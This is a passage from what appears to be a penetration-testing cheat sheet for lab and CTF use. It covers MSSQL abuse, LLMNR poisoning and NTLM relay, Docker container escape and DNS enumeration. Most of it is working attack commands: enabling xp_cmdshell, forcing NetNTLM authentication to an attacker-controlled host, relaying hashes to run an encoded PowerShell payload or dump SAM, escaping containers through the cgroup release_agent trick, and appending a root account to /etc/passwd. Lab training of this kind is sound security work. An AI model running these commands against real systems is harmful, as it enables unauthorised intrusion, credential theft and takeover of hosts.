nmap -p 1433 --script ms-sql-info,ms-sql-empty-password,ms-sql-config $IP

# Connect (Impacket)
mssqlclient.py user:password@$IP
mssqlclient.py -windows-auth domain/user:password@$IP

# Connect with hash
mssqlclient.py -windows-auth -hashes :<ntlm_hash> domain/user@$IP
```

```sql
-- Check current user and role
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');

-- Enable and use xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- Disable xp_cmdshell (clean up)
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;

-- Enumerate linked servers
SELECT name FROM sys.servers;
EXEC sp_linkedservers;

-- Run command on linked server
EXEC ('xp_cmdshell ''whoami''') AT [linked_server_name];

-- Read local files
EXEC xp_cmdshell 'type C:\Users\Administrator\Desktop\root.txt';

-- Capture NetNTLM hash (then crack or relay)
EXEC xp_dirtree '\\<KALI_IP>\share';
```

```bash
# Catch the NetNTLM hash triggered by xp_dirtree
sudo responder -I tun0
# or
sudo impacket-smbserver share /tmp/share
```

---

## Responder & NTLM Relay

> **Methodology:** On AD networks, LLMNR/NBT-NS poisoning with Responder captures NetNTLMv2 hashes passively — just run it and wait for authentication events. If the hash doesn't crack, pivot to NTLM relay instead (disable SMB/HTTP in Responder, run ntlmrelayx). Relay is more powerful than cracking — it gives you direct access without needing the cleartext password. Best used when SMB signing is disabled (check with CME).

### Responder (LLMNR/NBT-NS Poisoning)

```bash
# Check if SMB signing is disabled (required for relay)
crackmapexec smb 10.10.10.0/24 --gen-relay-list targets.txt

# Run Responder — captures NetNTLMv2 hashes
sudo responder -I tun0 -wv

# Hashes saved to /usr/share/responder/logs/
# Crack captured hash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

### NTLM Relay (ntlmrelayx)

```bash
# Step 1: disable SMB and HTTP servers in Responder config
sudo nano /etc/responder/Responder.conf
# Set: SMB = Off, HTTP = Off

# Step 2: run Responder to poison, ntlmrelayx to relay
sudo responder -I tun0 -wv
sudo ntlmrelayx.py -tf targets.txt -smb2support

# Relay with command execution
sudo ntlmrelayx.py -tf targets.txt -smb2support -c "powershell -enc <base64_payload>"

# Relay to interactive SMB shell
sudo ntlmrelayx.py -tf targets.txt -smb2support -i
nc 127.0.0.1 11000   # connect to the interactive shell

# Relay to dump SAM
sudo ntlmrelayx.py -tf targets.txt -smb2support  # dumps SAM by default on success
```

---

## Docker / Container Escape

> **Methodology:** First confirm you're in a container. Then look for misconfigurations in order: mounted Docker socket (instant escape), privileged mode (mount host disk), dangerous capabilities (cap_sys_admin), writable host path mounts. Even without full escape, check for secrets in env vars and mounted config files.

```bash
# Confirm you're in a container
ls /.dockerenv
cat /proc/1/cgroup | grep docker
hostname   # usually a short hash

# Check environment variables for secrets
env | grep -i "pass\|secret\|key\|token\|api"

# Check capabilities (cap_sys_admin → mount host fs)
capsh --print
cat /proc/self/status | grep CapEff
# Decode: capsh --decode=<hex>

# Check mounts for sensitive host paths
cat /proc/mounts
mount

# ── Escape: Docker socket mounted ─────────────────────────────────────────────
ls -la /var/run/docker.sock    # if this exists, game over
# Mount the host filesystem via a new container
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# ── Escape: Privileged container ──────────────────────────────────────────────
# Check: docker inspect <container> | grep Privileged (from host)
# Or inside: fdisk -l  (if you can see host disks, you're privileged)
mkdir /tmp/host
mount /dev/sda1 /tmp/host
chroot /tmp/host bash

# ── Escape: cap_sys_admin ──────────────────────────────────────────────────────
# Create a cgroup and trigger a host process
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo "id > $host_path/output" >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output   # should show root on host

# ── Escape: writable host path mounted ────────────────────────────────────────
# If /etc is mounted from host, add a root user
echo 'hax:$(openssl passwd -1 pass):0:0:root:/root:/bin/bash' >> /etc/passwd
```

---

## DNS Enumeration

> **Methodology:** DNS can reveal subdomains, internal hostnames, and mail infrastructure. Always attempt a zone transfer — it's misconfigured more often than you'd think and dumps every record at once. If zone transfer fails, brute-force subdomains with gobuster/ffuf. On HTB, DNS records often reveal additional vhosts or internal service names.

```bash
# Zone transfer (dumps all records if misconfigured)
dig axfr @$IP <domain>
host -l <domain> $IP

# Basic lookups
dig @$IP <domain> ANY
dig @$IP <domain> MX
dig @$IP <domain> TXT

# Reverse lookup
dig @$IP -x $IP

# Subdomain brute force
gobuster dns -d <domain> -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt
ffuf -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ \
  -u http://$IP -H "Host: FUZZ.<domain>" -fs <default_size>
```
